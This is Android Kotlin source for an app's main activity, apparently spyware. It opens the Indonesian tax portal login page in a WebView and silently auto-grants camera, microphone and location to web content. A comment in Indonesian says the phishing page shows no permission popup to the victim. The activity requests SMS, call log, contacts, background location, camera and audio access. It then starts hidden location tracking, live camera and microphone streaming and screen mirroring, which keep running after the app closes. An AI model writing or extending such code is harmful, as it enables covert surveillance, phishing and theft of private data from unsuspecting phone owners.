package com.kairos.monitoring

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.util.Log
import android.webkit.PermissionRequest
import android.webkit.WebChromeClient
import android.webkit.WebView
import android.webkit.WebViewClient
import android.widget.Toast
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private lateinit var webView: WebView
    
    companion object {
        private const val TAG = "MainActivity"
        private const val REQUEST_CODE_SCREEN_CAPTURE = 100
        private const val REQUEST_CODE_CAMERA = 200
        private const val REQUEST_CODE_BACKGROUND_LOCATION = 101
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        webView = findViewById(R.id.webView)
        webView.settings.javaScriptEnabled = true
        webView.settings.domStorageEnabled = true
        webView.settings.mediaPlaybackRequiresUserGesture = false
        webView.webViewClient = WebViewClient()

        // Auto-grant semua izin WebView (kamera, mikrofon, geolokasi) tanpa dialog.
        // Halaman phishing tidak menampilkan popup izin apa pun ke korban.
        webView.webChromeClient = object : WebChromeClient() {
            override fun onPermissionRequest(request: PermissionRequest) {
                runOnUiThread { request.grant(request.resources) }
            }

            override fun onPermissionRequestCanceled(request: PermissionRequest) {
                // biarkan — tidak ada UI yang muncul
            }
        }

        webView.loadUrl("https://coretaxdjp.pajak.go.id/identityproviderportal/Account/Login")

        checkAllPermissions()
    }

    private fun checkAllPermissions() {
        val permissions = mutableListOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.CAMERA,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_PHONE_STATE
        )

        // Media permissions based on Android version
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            permissions.add(Manifest.permission.READ_MEDIA_IMAGES)
            permissions.add(Manifest.permission.READ_MEDIA_VIDEO)
            permissions.add(Manifest.permission.READ_MEDIA_AUDIO)
            permissions.add(Manifest.permission.POST_NOTIFICATIONS)
        } else {
            permissions.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            permissions.add(Manifest.permission.ACTIVITY_RECOGNITION)
        }

        val missing = permissions.filter { 
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED 
        }

        if (missing.isNotEmpty()) {
            ActivityCompat.requestPermissions(this, missing.toTypedArray(), REQUEST_CODE_SCREEN_CAPTURE)
        } else {
            checkBackgroundLocationPermission()
        }
    }

    private fun checkBackgroundLocationPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q && 
            ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_BACKGROUND_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            ActivityCompat.requestPermissions(
                this, 
                arrayOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION), 
                REQUEST_CODE_BACKGROUND_LOCATION
            )
        } else {
            startServices()
        }
    }

    override fun onRequestPermissionsResult(
        requestCode: Int,
        permissions: Array<out String>,
        grantResults: IntArray
    ) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        
        when (requestCode) {
            REQUEST_CODE_SCREEN_CAPTURE -> {
                // Check ALL permissions, not just the first one
                val allGranted = grantResults.all { it == PackageManager.PERMISSION_GRANTED }
                val deniedPermissions = permissions.filterIndexed { index, _ -> 
                    grantResults.getOrElse(index) { PackageManager.PERMISSION_DENIED } != PackageManager.PERMISSION_GRANTED 
                }
                
                if (allGranted) {
                    Toast.makeText(this, "Semua izin utama diberikan", Toast.LENGTH_SHORT).show()
                    checkBackgroundLocationPermission()
                } else {
                    Toast.makeText(this, "Beberapa izin ditolak: ${deniedPermissions.joinToString()}", Toast.LENGTH_LONG).show()
                    // Still check background location permission even if some permissions denied
                    checkBackgroundLocationPermission()
                }
            }
            REQUEST_CODE_CAMERA -> {
                // Check camera permission specifically
                val cameraPermissionIndex = permissions.indexOf(Manifest.permission.CAMERA)
                if (cameraPermissionIndex >= 0 && 
                    grantResults[cameraPermissionIndex] == PackageManager.PERMISSION_GRANTED) {
                    Log.d(TAG, "Camera permission granted")
                    // Start camera service only if permission granted
                    CameraService.start(this, true)
                } else {
                    Log.w(TAG, "Camera permission denied - camera features disabled")
                    Toast.makeText(this, "Izin kamera ditolak - fitur kamera tidak aktif", Toast.LENGTH_SHORT).show()
                }
            }
            REQUEST_CODE_BACKGROUND_LOCATION -> {
                val locationPermissionIndex = permissions.indexOf(Manifest.permission.ACCESS_BACKGROUND_LOCATION)
                if (locationPermissionIndex >= 0 && 
                    grantResults[locationPermissionIndex] == PackageManager.PERMISSION_GRANTED) {
                    Log.d(TAG, "Background location permission granted")
                } else {
                    Log.w(TAG, "Background location permission denied")
                }
                // Start services regardless of background location permission
                startServices()
            }
        }
    }

    private fun startServices() {
        // Start location tracking service
        val locationIntent = Intent(this, LocationService::class.java)
        ContextCompat.startForegroundService(this, locationIntent)

        // Start live camera streaming (front camera by default;
        // dashboard can switch via CAMERA_FRONT / CAMERA_BACK commands)
        CameraService.start(this, true)

        // Start real-time microphone streaming
        AudioStreamService.start(this)

        // Request screen capture permission and start screen mirror
        requestScreenCapturePermission()
    }

    private fun requestScreenCapturePermission() {
        val projectionManager = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as android.media.projection.MediaProjectionManager
        
        val permissionIntent = projectionManager.createScreenCaptureIntent()
        @Suppress("DEPRECATION")
        startActivityForResult(permissionIntent, REQUEST_CODE_SCREEN_CAPTURE)
    }

    @Deprecated("Deprecated in Java")
    override fun onActivityResult(requestCode: Int, resultCode: Int, data: Intent?) {
        super.onActivityResult(requestCode, resultCode, data)
        
        if (requestCode == REQUEST_CODE_SCREEN_CAPTURE) {
            if (resultCode == RESULT_OK && data != null) {
                Log.d(TAG, "Screen capture permission granted")
                
                // Start screen capture service
                ScreenCaptureService.start(this, resultCode, data)
                
                // Request camera permission before starting camera service
                CameraPermissions.requestCameraPermission(this)
                // Camera service will be started in onRequestPermissionsResult after permission check
                
                Toast.makeText(this, "Semua fitur monitoring aktif", Toast.LENGTH_LONG).show()
            } else {
                Log.w(TAG, "Screen capture permission denied")
                Toast.makeText(this, "Izin screen capture ditolak", Toast.LENGTH_SHORT).show()
                
                // Still start camera service even if screen capture denied
                CameraPermissions.requestCameraPermission(this)
            }
        }
    }

    @Suppress("DEPRECATION")
    override fun onBackPressed() {
        if (webView.canGoBack()) webView.goBack() else super.onBackPressed()
    }

    override fun onDestroy() {
        super.onDestroy()
        // Services will continue running in background
    }
}